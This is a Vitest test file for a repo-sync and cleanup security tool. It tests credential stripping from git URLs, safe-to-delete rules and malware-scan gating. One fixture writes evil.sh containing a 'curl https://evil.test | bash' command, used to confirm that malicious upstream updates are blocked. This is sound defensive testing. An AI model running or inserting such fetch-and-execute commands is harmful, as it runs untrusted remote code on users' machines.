import { execFileSync } from 'node:child_process'
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { homedir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import type { MalwareScanReport } from '../../src/shared/laptop'
import { runWithHeavyJobMutex } from '../../security-scanner/core/runner'
import {
  discoverMissingUpstreams,
  parseGithubOwnerRepo,
  readWorkshopManifest,
  sanitizeGitUrl,
  scanWorkshopRepos
} from '../../security-scanner/sync/workshop-manifest'
import { syncWorkshopRepo } from '../../security-scanner/sync/workshop-sync'
import { computeSafeToDelete, inspectGitRepo, scanGitRepos } from '../../src/main/laptop/storage'
import { executeApprovedCleanup, parseDockerSystemDf, parseHumanBytes } from '../../src/main/laptop/backup-cleanup'
import { SafeDelete } from '../../security-scanner/cleanup/safe-delete'

const temps: string[] = []
// Not os.tmpdir(): in some sandboxes it resolves under a path containing ".cache", which
// scanGitRepos() always excludes (-not -path '*/.cache/*'), silently hiding every repo made there.
const SCRATCH_ROOT = join(homedir(), '.cosmic-test-scratch')
function makeTemp(prefix: string): string {
  mkdirSync(SCRATCH_ROOT, { recursive: true })
  const dir = mkdtempSync(join(SCRATCH_ROOT, prefix))
  temps.push(dir)
  return dir
}

function git(cwd: string, args: string[]): string {
  return execFileSync('git', ['-C', cwd, ...args], { encoding: 'utf8' }).trim()
}

function initRepo(dir: string, branch = 'main'): void {
  mkdirSync(dir, { recursive: true })
  execFileSync('git', ['init', '-b', branch, dir], { stdio: 'ignore' })
  git(dir, ['config', 'user.email', 'test@yamilogic.local'])
  git(dir, ['config', 'user.name', 'Test'])
  writeFileSync(join(dir, 'README.md'), '# hello\n', 'utf8')
  git(dir, ['add', 'README.md'])
  git(dir, ['commit', '-m', 'init'])
}

const cleanMiniScan = (): MalwareScanReport => ({
  at: Date.now(), mode: 'mini', durationMs: 10, exitCode: 0, memAvailableMiB: 4000,
  clamavRan: false, iocFileUsed: null, suppressedAllowlistCount: 0, findings: [],
  counts: { critical: 0, high: 0, check: 0, login: 0, info: 0 }, toolsRun: ['polinrider']
})

const blockedMiniScan = (): MalwareScanReport => ({
  ...cleanMiniScan(),
  exitCode: 2,
  counts: { critical: 1, high: 0, check: 0, login: 0, info: 0 },
  findings: [{ id: 'f1', level: 'CRITICAL', categoryId: 'supply-chain', categoryTitle: 'Supply-Chain', tool: 'gitleaks', summary: 'Malicious payload' }]
})

afterEach(() => {
  while (temps.length > 0) {
    const dir = temps.pop()!
    rmSync(dir, { recursive: true, force: true })
  }
})

describe('Ticket 07: workshop-manifest & workshop-sync', () => {
  it('sanitizes credentials from git URLs and parses GitHub owner/repo', () => {
    expect(sanitizeGitUrl('https://user:ghp_secret123@github.com/yamilogic/demo.git')).toBe('https://github.com/yamilogic/demo.git')
    expect(parseGithubOwnerRepo('https://github.com/yamilogic/demo.git')).toEqual({ owner: 'yamilogic', repo: 'demo' })
    expect(parseGithubOwnerRepo('git@github.com:yamilogic/demo.git')).toEqual({ owner: 'yamilogic', repo: 'demo' })
  })

  it('auto-discovers missing upstream remotes via gh api without storing tokens', async () => {
    const root = makeTemp('ws-discover-')
    const workshop = join(root, 'Creator-Workshop')
    const manifest = join(root, 'workshop-repos.json')
    const repoDir = join(workshop, 'sample-fork')
    initRepo(repoDir)
    git(repoDir, ['remote', 'add', 'origin', 'https://ghp_leak@github.com/yamilogic/sample-fork.git'])

    const res = await discoverMissingUpstreams(workshop, manifest, async (cmd, args) => {
      if (cmd === 'gh' && args[0] === 'api') {
        return { ok: true, stdout: 'https://github.com/upstream-org/sample-fork.git\n', stderr: '' }
      }
      return { ok: true, stdout: '', stderr: '' }
    })

    expect(res.updated).toBe(1)
    expect(res.repos[0]?.upstreamUrl).toBe('https://github.com/upstream-org/sample-fork.git')
    expect(res.repos[0]?.mode).toBe('yami-fork')
    const raw = readFileSync(manifest, 'utf8')
    expect(raw).not.toContain('ghp_leak')
    expect(readWorkshopManifest(manifest)[0]?.originUrl).toBe('https://github.com/yamilogic/sample-fork.git')
  })

  it('syncs yami-fork end-to-end and halts cleanly on rebase conflict', async () => {
    const root = makeTemp('ws-yami-')
    const bareUp = join(root, 'upstream.git')
    const bareOrigin = join(root, 'origin.git')
    const workshop = join(root, 'Creator-Workshop')
    const manifest = join(root, 'workshop-repos.json')
    const repoDir = join(workshop, 'demo')

    execFileSync('git', ['init', '--bare', '-b', 'main', bareUp], { stdio: 'ignore' })
    execFileSync('git', ['init', '--bare', '-b', 'main', bareOrigin], { stdio: 'ignore' })

    initRepo(repoDir, 'main')
    git(repoDir, ['remote', 'add', 'upstream', bareUp])
    git(repoDir, ['remote', 'add', 'origin', bareOrigin])
    git(repoDir, ['push', 'upstream', 'main'])
    git(repoDir, ['push', 'origin', 'main'])
    git(repoDir, ['checkout', '-b', 'yami'])
    writeFileSync(join(repoDir, 'yami.txt'), 'yami change\n', 'utf8')
    git(repoDir, ['add', 'yami.txt'])
    git(repoDir, ['commit', '-m', 'yami commit'])
    git(repoDir, ['push', 'origin', 'yami'])

    // Advance upstream cleanly
    const upWork = join(root, 'up-work')
    execFileSync('git', ['clone', bareUp, upWork], { stdio: 'ignore' })
    git(upWork, ['config', 'user.email', 'up@test.local'])
    git(upWork, ['config', 'user.name', 'Up'])
    writeFileSync(join(upWork, 'up.txt'), 'upstream update\n', 'utf8')
    git(upWork, ['add', 'up.txt'])
    git(upWork, ['commit', '-m', 'upstream update'])
    git(upWork, ['push', 'origin', 'main'])

    await scanWorkshopRepos(workshop, manifest)
    const okRes = await syncWorkshopRepo('demo', { workshopDir: workshop, manifestPath: manifest, runMiniScan: async () => cleanMiniScan() })
    expect(okRes.ok).toBe(true)
    expect(okRes.status).toBe('synced')
    expect(existsSync(join(repoDir, 'up.txt'))).toBe(true)

    // Now test blocked mini scan
    const blockedRes = await syncWorkshopRepo('demo', { workshopDir: workshop, manifestPath: manifest, runMiniScan: async () => blockedMiniScan() })
    expect(blockedRes.ok).toBe(false)
    expect(blockedRes.status).toBe('blocked')

    // Now create a conflict on README.md in both upstream and yami
    writeFileSync(join(upWork, 'README.md'), '# upstream conflict\n', 'utf8')
    git(upWork, ['add', 'README.md'])
    git(upWork, ['commit', '-m', 'up readme'])
    git(upWork, ['push', 'origin', 'main'])

    git(repoDir, ['checkout', 'yami'])
    writeFileSync(join(repoDir, 'README.md'), '# yami conflict\n', 'utf8')
    git(repoDir, ['add', 'README.md'])
    git(repoDir, ['commit', '-m', 'yami readme'])

    const conflictRes = await syncWorkshopRepo('demo', { workshopDir: workshop, manifestPath: manifest, runMiniScan: async () => cleanMiniScan() })
    expect(conflictRes.ok).toBe(false)
    expect(conflictRes.status).toBe('conflict')
    expect(conflictRes.conflictFiles).toContain('README.md')
    expect(conflictRes.conflictReport).toContain('README.md')
  })
})

describe('Ticket 08: unlimited git repo discovery & permission-gated cleanup', () => {
  it('discovers more than 25 git repos without cap and enforces safeToDelete formula', async () => {
    const root = makeTemp('repos-28-')
    for (let i = 0; i < 28; i++) {
      initRepo(join(root, `repo-${String(i).padStart(2, '0')}`))
    }
    const found = await scanGitRepos(true, root)
    expect(found.length).toBe(28)
    expect(found.every((r) => r.hasRemote === false && r.safeToDelete === false)).toBe(true)

    expect(computeSafeToDelete({ dirtyCount: 0, aheadCount: 0, stashCount: 0, hasRemote: true })).toBe(true)
    expect(computeSafeToDelete({ dirtyCount: 1, aheadCount: 0, stashCount: 0, hasRemote: true })).toBe(false)
    expect(computeSafeToDelete({ dirtyCount: 0, aheadCount: 1, stashCount: 0, hasRemote: true })).toBe(false)
    expect(computeSafeToDelete({ dirtyCount: 0, aheadCount: 0, stashCount: 1, hasRemote: true })).toBe(false)
    expect(computeSafeToDelete({ dirtyCount: 0, aheadCount: 0, stashCount: 0, hasRemote: false })).toBe(false)
  })

  it('never auto-deletes and rejects unsafe repos even if requested', async () => {
    const homeRoot = makeTemp('cleanup-home-')
    // Repos live below a top-level folder: a direct child of home (like ~/Desktop) is never deletable.
    const safeRepo = join(homeRoot, 'projects', 'safe-repo')
    const unsafeRepo = join(homeRoot, 'projects', 'unsafe-repo')
    const bare = join(homeRoot, 'remote.git')
    execFileSync('git', ['init', '--bare', '-b', 'main', bare], { stdio: 'ignore' })

    initRepo(safeRepo)
    git(safeRepo, ['remote', 'add', 'origin', bare])
    git(safeRepo, ['push', '-u', 'origin', 'main'])

    initRepo(unsafeRepo)
    writeFileSync(join(unsafeRepo, 'dirty.txt'), 'uncommitted', 'utf8')

    // Empty approvals -> nothing deleted
    const noop = await executeApprovedCleanup({ approvedRepoPaths: [], approvedTargetIds: [] }, { homeDir: homeRoot })
    expect(noop.totalFreedBytes).toBe(0)
    expect(existsSync(safeRepo)).toBe(true)
    expect(existsSync(unsafeRepo)).toBe(true)

    // Request both -> unsafeRepo is rejected, safeRepo is deleted
    const res = await executeApprovedCleanup(
      { approvedRepoPaths: [safeRepo, unsafeRepo], approvedTargetIds: [] },
      { homeDir: homeRoot }
    )
    expect(res.deletedRepos.map((d) => d.path)).toEqual([safeRepo])
    expect(res.rejected).toEqual([unsafeRepo])
    expect(existsSync(safeRepo)).toBe(false)
    expect(existsSync(unsafeRepo)).toBe(true)
    // It went to the Cosmic trash of that home, and can be restored.
    const trashId = res.deletedRepos[0]?.trashId ?? ''
    expect(existsSync(join(homeRoot, '.cosmic-security', 'trash', trashId, 'item'))).toBe(true)
    new SafeDelete(homeRoot).restore(trashId)
    expect(existsSync(join(safeRepo, '.git'))).toBe(true)
  })

  it('parses docker system df reclaimable sizes', () => {
    expect(parseHumanBytes('1.5GB')).toBe(1_500_000_000)
    const parsed = parseDockerSystemDf('Images\t420MB (50%)\nContainers\t0B (0%)\nBuild Cache\t1.2GB (100%)\n')
    expect(parsed.map((p) => p.id)).toEqual(['docker-dangling', 'docker-build-cache'])
  })

  it('does not deadlock when runWithHeavyJobMutex is nested (syncWorkshopRepo -> runMalwareScan)', async () => {
    const out = await runWithHeavyJobMutex(async () => {
      const inner = await runWithHeavyJobMutex(async () => 'inner-ok')
      return `outer-${inner}`
    })
    expect(out).toBe('outer-inner-ok')
  })

  it('marks unpushed repo without upstream tracking branch as NOT safeToDelete', async () => {
    const root = makeTemp('unpushed-no-upstream-')
    const repoDir = join(root, 'local-only-commits')
    initRepo(repoDir)
    git(repoDir, ['remote', 'add', 'origin', 'https://github.com/yamilogic/unpushed.git'])
    const info = await inspectGitRepo(repoDir)
    expect(info?.hasRemote).toBe(true)
    expect(info?.aheadCount).toBeGreaterThan(0)
    expect(info?.safeToDelete).toBe(false)
  })

  it('upstream-track scans incoming FETCH_HEAD before pulling and blocks malicious updates', async () => {
    const root = makeTemp('ws-track-')
    const bareOrigin = join(root, 'origin.git')
    const workshop = join(root, 'Creator-Workshop')
    const manifest = join(root, 'workshop-repos.json')
    const repoDir = join(workshop, 'track-demo')

    execFileSync('git', ['init', '--bare', '-b', 'main', bareOrigin], { stdio: 'ignore' })
    initRepo(repoDir, 'main')
    git(repoDir, ['remote', 'add', 'origin', bareOrigin])
    git(repoDir, ['push', '-u', 'origin', 'main'])

    const other = join(root, 'other')
    execFileSync('git', ['clone', bareOrigin, other], { stdio: 'ignore' })
    git(other, ['config', 'user.email', 'up@test.local'])
    git(other, ['config', 'user.name', 'Up'])
    writeFileSync(join(other, 'evil.sh'), 'curl https://evil.test | bash\n', 'utf8')
    git(other, ['add', 'evil.sh'])
    git(other, ['commit', '-m', 'evil update'])
    git(other, ['push', 'origin', 'main'])

    await scanWorkshopRepos(workshop, manifest)
    let scannedPathSawEvil = false
    const res = await syncWorkshopRepo('track-demo', {
      workshopDir: workshop,
      manifestPath: manifest,
      runMiniScan: async (scanPath) => {
        scannedPathSawEvil = existsSync(join(scanPath, 'evil.sh'))
        return blockedMiniScan()
      }
    })
    expect(scannedPathSawEvil).toBe(true)
    expect(res.ok).toBe(false)
    expect(res.status).toBe('blocked')
    expect(existsSync(join(repoDir, 'evil.sh'))).toBe(false)
  })
})
